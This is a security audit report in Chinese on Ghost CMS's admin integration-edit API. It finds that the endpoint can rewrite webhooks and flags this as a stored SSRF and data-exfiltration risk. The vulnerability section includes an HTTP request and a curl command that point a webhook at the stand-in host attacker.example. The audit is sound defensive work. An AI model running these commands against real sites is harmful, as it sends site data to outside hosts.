# 接口审计报告

## 1. 审计入口
- 审计函数：`api.integrations.edit`
- 路由/URL：`PUT /ghost/api/admin/integrations/:id`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js:72`
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | `frame.options.id` | 字符串 | 是 | 目标 integration |
| 请求体 | `name` | `data.name` | 字符串 | 是 | 可选 |
| 请求体 | `icon_image` | `data.icon_image` | URL/路径字符串 | 是 | 可选 |
| 请求体 | `description` | `data.description` | 字符串 | 是 | 可选 |
| 请求体 | `webhooks` | `data.webhooks` | 数组 | 是 | 可选，可能含 target_url |
| 查询参数 | `include` | `frame.options.include` | 字符串 | 是 | 允许 `api_keys`,`webhooks` |
| 请求头 | `Authorization` | 管理鉴权链 | `Ghost <jwt>` | 是 | token 或 session |

## 3. 数据流分析
1. 路由定义于 `routes.js:72`：`router.put('/integrations/:id', mw.authAdminApi, http(api.integrations.edit))`。
2. endpoint 见 `integrations.js`：
   - 允许修改 `name/icon_image/description/webhooks`
   - 调用 `integrationsService.edit(data, options)`
3. `IntegrationsService.edit()` 见 `ghost/core/core/server/services/integrations/integrations-service.js`：
   - 普通编辑分支调用 `IntegrationModel.edit(data, {require:true})`
   - 若带 `keyid` 则进入 API key 刷新分支
4. `Integration` 模型把 `webhooks` 设为 `editable: true`，因此 integration 编辑可连带更新 webhook 配置。
5. 这意味着一个 integration 编辑接口实际上也是 webhook 配置写入口。

## 4. 漏洞列表

### 漏洞 1: 通过 integration 编辑链路可批量修改 webhook，形成存储型 SSRF 配置面
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  该接口允许请求体携带 `webhooks`，模型层将其视为可编辑关系。若调用方修改其中的 `target_url/event`，后续 webhook 触发时会由 Ghost 服务端向新地址发 POST，请求链路与单独的 `/webhooks/:id` 编辑接口等价。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/integrations/:id` + `data.webhooks[*].target_url`
  -> `integrationsService.edit`
  -> `IntegrationModel.edit(... editable webhooks)`
  -> webhook 持久化
  -> 后续事件触发时服务端外联
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/integrations/<id> HTTP/1.1
Host: target
Authorization: Ghost <admin-token>
Content-Type: application/json

{
  "integrations": [{
    "webhooks": [{
      "event": "post.published",
      "target_url": "https://attacker.example/hook"
    }]
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X PUT \
  -H 'Authorization: Ghost <admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"integrations":[{"webhooks":[{"event":"post.published","target_url":"https://attacker.example/hook"}]}]}' \
  https://target/ghost/api/admin/integrations/<id>
```
- 影响：
  可通过 integration 编辑入口隐藏式建立/修改 SSRF 与数据外发通道。
- 利用前提：
  需要后台身份。
- 现有防护：
  后台鉴权。
- 绕过/失败原因分析：
  当前未见 target_url 白名单或私网限制。

## 5. 待验证点
- `webhooks` 在该接口中的精确序列化/反序列化格式。
- staff token 是否可编辑 integration。

## 6. 结论
该接口的真正高风险点是“编辑 integration 也能改 webhook”，应与 webhook SSRF 风险一并看待。
